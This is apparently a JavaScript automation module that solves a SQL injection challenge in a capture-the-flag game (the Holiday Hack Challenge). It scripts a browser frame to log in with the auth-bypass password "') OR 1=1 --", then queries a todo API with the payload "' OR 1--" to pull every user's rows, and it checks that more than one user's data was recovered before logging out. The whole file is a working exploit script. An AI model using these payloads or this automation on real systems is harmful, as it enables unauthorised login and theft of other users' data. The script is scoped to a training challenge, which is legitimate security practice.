'use strict';

const {ChallengeSessionManager}=require('./challenge-session.cjs');

const ORIGIN='https://sqli.2026.holidayhackchallenge.com';
const LOGIN_PASSWORD="') OR 1=1 --";
const SEARCH_PAYLOAD="' OR 1--";
const sleep=ms=>new Promise(resolve=>setTimeout(resolve,ms));

function validateRows(rows){
 if(!Array.isArray(rows))return {valid:false,reason:'response-not-array'};
 const safe=rows.filter(row=>row&&Number.isInteger(row.id)&&Number.isInteger(row.user_id)&&Number.isInteger(row.item_order)&&typeof row.item==='string');
 const userIds=[...new Set(safe.map(row=>row.user_id))].sort((a,b)=>a-b);
 return {valid:safe.length===rows.length&&rows.length>=2&&userIds.length>=2,rowCount:safe.length,userCount:userIds.length,userIds};
}

async function findFrame(manager,{timeoutMs=12000}={}){
 const end=Date.now()+timeoutMs;
 while(Date.now()<end){
  const matches=manager.frames({challengeOnly:true}).filter(entry=>{try{return new URL(entry.location).origin===ORIGIN;}catch{return false;}});
  if(matches.length===1)return matches[0];if(matches.length>1)throw Error('Ambiguous SQL Injection challenge frames');await sleep(100);
 }
 return null;
}

async function login(frame){
 if(new URL(frame.url()).origin!==ORIGIN)throw Error('Unexpected SQL challenge origin');
 const username=frame.locator('form[action$="/login"] input[name="username"]'),password=frame.locator('form[action$="/login"] input[name="password"]'),submit=frame.locator('form[action$="/login"] button[type="submit"]');
 const counts=await Promise.all([username.count(),password.count(),submit.count()]);
 if(counts.every(count=>count===0))return {status:'already-authenticated'};
 if(!counts.every(count=>count===1))return {status:'login-surface-ambiguous',counts};
 await username.fill('angel');await password.fill(LOGIN_PASSWORD);
 await Promise.all([frame.waitForNavigation({waitUntil:'domcontentloaded'}),submit.click()]);
 if(frame.url().startsWith(`${ORIGIN}/login`))return {status:'login-rejected'};
 try{await username.waitFor({state:'detached',timeout:5000});}
 catch{return {status:'login-rejected'};}
 return {status:'authenticated'};
}

async function recoverRows(frame){
 let response;
 for(let attempt=0;attempt<5;attempt++){
  response=await frame.evaluate(async payload=>{
   const result=await fetch(`/api/todo?search=${encodeURIComponent(payload)}`,{credentials:'same-origin',headers:{Accept:'application/json'}});
   return {ok:result.ok,status:result.status,contentType:result.headers.get('content-type')||'',body:await result.text()};
  },SEARCH_PAYLOAD);
  if(response.ok||![401,403,429,500,502,503,504].includes(response.status))break;
  await sleep(250);
 }
 if(!response.ok||!response.contentType.includes('application/json'))return {status:'todo-request-failed',httpStatus:response.status};
 let rows;try{rows=JSON.parse(response.body);}catch{return {status:'todo-response-invalid'};}
 const evidence=validateRows(rows);return evidence.valid?{status:'both-lists-recovered',evidence}:{status:'todo-evidence-insufficient',evidence};
}

async function logout(frame){
 const controls=frame.locator('form[action$="/logout"] button[type="submit"],a[href="/logout"]');
 const count=await controls.count();if(count!==1)return {status:count?'logout-ambiguous':'logout-unavailable',count};
 await Promise.all([frame.waitForNavigation({waitUntil:'domcontentloaded'}),controls.click()]);return {status:'logged-out'};
}

async function completionBanner(frame){
 return frame.evaluate(()=>{
  const banner=document.querySelector('#completion-banner,.completion-banner');
  const text=(banner?.textContent||'').replace(/\s+/g,' ').trim().slice(0,240);
  const style=banner?getComputedStyle(banner):null;
  const visible=!!banner&&!banner.hidden&&style?.display!=='none'&&style?.visibility!=='hidden'&&banner.getClientRects().length>0;
  return {present:!!banner,visible,text,observed:visible&&/progress has been saved|Thanks for retrieving/i.test(text)};
 });
}

async function solveSqlInjectionStory(game,{state,navigate,record=async()=>{},rehearsal=false,timeoutMs=12000}={}){
 if(typeof state!=='function'||typeof navigate!=='function')return {status:'story-actions-unavailable'};
 const before=await state(game),priorCompleted=before?.progression?.tokens?.includes('termSqlInjection_completed')===true;
 await game.bringToFront?.();
 const manager=await new ChallengeSessionManager(game,{objectiveId:'objSqlInjection',record}).start();
 try{
  let found=await findFrame(manager,{timeoutMs:750});
  if(!found){
   const opened=await require('./campaign.cjs').openTerminal(game,{state,navigate,terminal:/^termSqlInjection(?:\s|$)/i});
   if(opened.status!=='terminal-clicked')return {status:'needs-challenge-open',activation:opened};
   found=await findFrame(manager,{timeoutMs});
  }
  if(!found)return {status:'runtime-missing',diagnostic:await manager.inspect({limit:20})};
  const authentication=await login(found.frame);if(!['authenticated','already-authenticated'].includes(authentication.status))return {status:'authentication-failed',authentication};
  const recovery=await recoverRows(found.frame);if(recovery.status!=='both-lists-recovered')return recovery;
  await record('sql_injection_lists_recovered',recovery.evidence);
  const signedOut=await logout(found.frame);if(signedOut.status!=='logged-out')return {status:'logout-unverified',logout:signedOut,evidence:recovery.evidence};
  const completion=await completionBanner(found.frame);
  const after=await state(game),tokens=after?.progression?.tokens||[];
  const challengeCompleted=tokens.includes('termSqlInjection_completed')===true,objectiveCompleted=tokens.includes('objSqlInjection_completed')===true;
  const completed=completion.observed||challengeCompleted;
  await record('sql_injection_story_completion',{rowsRecovered:recovery.evidence.rowCount,userCount:recovery.evidence.userCount,bannerObserved:completion.observed,challengeCompleted,objectiveCompleted,priorCompleted});
  return {status:completed?'technical-complete':'completion-unverified',evidence:recovery.evidence,logoutStatus:signedOut.status,completionBanner:completion,challengeCompleted,objectiveCompleted,priorCompleted,rehearsal};
 }finally{await manager.stop();}
}

async function solveSqlInjection(game,{ctfProvider,activateChallenge,record=async()=>{},timeoutMs=12000}={}){
 if(!ctfProvider&&typeof activateChallenge!=='function')return {status:'challenge-activation-required'};await game.bringToFront?.();
 const manager=await new ChallengeSessionManager(game,{objectiveId:'objSqlInjection',record}).start();
 try{
  let found=await findFrame(manager,{timeoutMs:750});
  if(!found){const opened=ctfProvider?await ctfProvider.openTerminal('objSqlInjection'):await activateChallenge();if(opened.status!=='terminal-clicked'&&opened.status!=='selected')return {status:'needs-challenge-open',activation:opened};found=await findFrame(manager,{timeoutMs});}
  if(!found)return {status:'runtime-missing',diagnostic:await manager.inspect({limit:20})};
  const authentication=await login(found.frame);if(!['authenticated','already-authenticated'].includes(authentication.status))return {status:'authentication-failed',authentication};
  const recovery=await recoverRows(found.frame);if(recovery.status!=='both-lists-recovered')return recovery;
  await record('sql_injection_lists_recovered',recovery.evidence);
  const signedOut=await logout(found.frame);
  return {status:'technical-complete',evidence:recovery.evidence,logoutStatus:signedOut.status};
 }finally{await manager.stop();}
}

module.exports={ORIGIN,LOGIN_PASSWORD,SEARCH_PAYLOAD,validateRows,findFrame,login,recoverRows,logout,completionBanner,solveSqlInjection,solveSqlInjectionStory};
